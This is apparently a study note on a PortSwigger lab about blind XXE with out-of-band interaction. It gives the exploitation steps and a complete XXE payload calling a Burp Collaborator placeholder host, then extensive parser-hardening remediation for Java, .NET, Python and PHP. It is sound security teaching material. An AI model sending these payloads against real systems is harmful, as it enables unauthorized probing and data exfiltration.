# Lab: Blind XXE with out-of-band interaction

Blind XXE with out-of-band interaction exploits a vulnerability where the XML parser processes external entities but does not reflect their content in the response, detected via external network interactions like DNS lookups or HTTP requests to a controlled server. In this PortSwigger lab, the "Check stock" feature parses XML silently, requiring Burp Collaborator to confirm the vulnerability by capturing outbound traffic.

## Exploitation Steps

- Visit a product page, click "Check stock," and intercept the POST request in Burp Suite Professional.

- Insert the DOCTYPE between the XML declaration and `<stockCheck>`: `<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> ]>`, using a Collaborator payload (right-click to insert).

- Replace `<productId>` value with `&xxe;`; forward the request.

- Poll Burp Collaborator; DNS and HTTP interactions confirm the blind XXE as the parser fetches the external URL.

## Complete Payload Example

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [ <!ENTITY xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

- Academy labs block arbitrary external domains, mandating Burp Collaborator's public server; interactions appear seconds after polling.

## Detection Notes

- Local tests like `http://127.0.0.1` may not generate observable traffic, while OOB payloads (e.g., to oastify.com) mimic Collaborator for confirmation outside labs. This proves exploitation without visible feedback, enabling further data exfiltration via repeated interactions.

## Remediation

The fix is a **parser configuration** change, not input filtering — stripping `<!ENTITY` or `SYSTEM` from the request body is trivially bypassed with encoding and nesting. Disable the feature the parser does not need.

1. **Reject DTDs outright.** If the application never uses a DOCTYPE — which is true of virtually every XML API endpoint, including a stock-check request — configure the parser to refuse documents that declare one. This is the strongest control because it kills general entities, parameter entities and external DTD loading in a single setting, and it fails *loudly* on the attacker's payload.

    ```java
    DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
    dbf.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true);
    DocumentBuilder db = dbf.newDocumentBuilder();
    ```

2. **If a DTD is genuinely required, disable external resolution.** Turn off external general entities, external parameter entities and external DTD loading, and switch on secure processing. The parameter-entity setting matters as much as the general-entity one — the out-of-band variants of this attack are built on parameter entities.

    ```java
    dbf.setFeature("http://xml.org/sax/features/external-general-entities", false);
    dbf.setFeature("http://xml.org/sax/features/external-parameter-entities", false);
    dbf.setFeature("http://apache.org/xml/features/nonvalidating/load-external-dtd", false);
    dbf.setFeature(XMLConstants.FEATURE_SECURE_PROCESSING, true);
    dbf.setXIncludeAware(false);
    dbf.setExpandEntityReferences(false);
    ```

    Apply the equivalent to *every* XML entry point in the codebase — `SAXParserFactory`, `XMLInputFactory` (`javax.xml.stream.supportDTD` = `false`), `TransformerFactory` and `SchemaFactory` each have their own settings, and hardening only the `DocumentBuilderFactory` leaves the others open.

3. **Set an empty external-access policy** so the parser has no protocol handler to reach the attacker's host with, even if a DTD slips through:

    ```java
    dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_DTD, "");
    dbf.setAttribute(XMLConstants.ACCESS_EXTERNAL_SCHEMA, "");
    ```

4. **Per-platform equivalents:**

    ```csharp
    // .NET — prohibit DTDs and remove the resolver used to fetch them
    var settings = new XmlReaderSettings {
        DtdProcessing = DtdProcessing.Prohibit,
        XmlResolver  = null
    };
    using var reader = XmlReader.Create(stream, settings);
    ```

    ```python
    # Python — use defusedxml instead of the stdlib parsers
    from defusedxml.ElementTree import fromstring
    doc = fromstring(body)   # raises on DTDs / entity declarations
    ```

    ```php
    // PHP (libxml) — never pass the flags that re-enable entity substitution
    // or external DTD loading; parse with the defaults.
    $doc = new DOMDocument();
    $doc->loadXML($body);            // no LIBXML_NOENT, no LIBXML_DTDLOAD
    ```

5. **Stop accepting XML where you do not need it.** This lab's endpoint carries three scalar fields. A JSON body with a schema removes the entire attack surface; if a client must post XML, parse it through one hardened, centrally-owned helper rather than instantiating a factory at each call site.

6. **Default-deny egress from application servers** (outbound DNS and HTTP to the internet). This does not fix the parser, and it will not stop file reads or internal SSRF — but it removes the out-of-band channel this lab depends on, turning a silent exfiltration primitive into a request that simply hangs. Treat it as containment, and log the blocked resolutions: an app server suddenly resolving a random subdomain is a strong XXE indicator in its own right.

> [!warning]
> Hardening one parser is not remediation. Grep the whole codebase for every XML factory and reader — dependencies and file-upload/SOAP/SAML handlers routinely construct their own parsers with unsafe defaults.

## Related
- [[XML-eXternal-entity(XXE)-Injection]] — parent concept and methodology
- [[Lab-Blind-XXE-with-out-of-band-interaction-via-XML-parameter-entities]] — parameter-entity variant
- [[Lab-Exploiting-XXE-to-perform-SSRF-attacks]] — XXE-driven SSRF lab
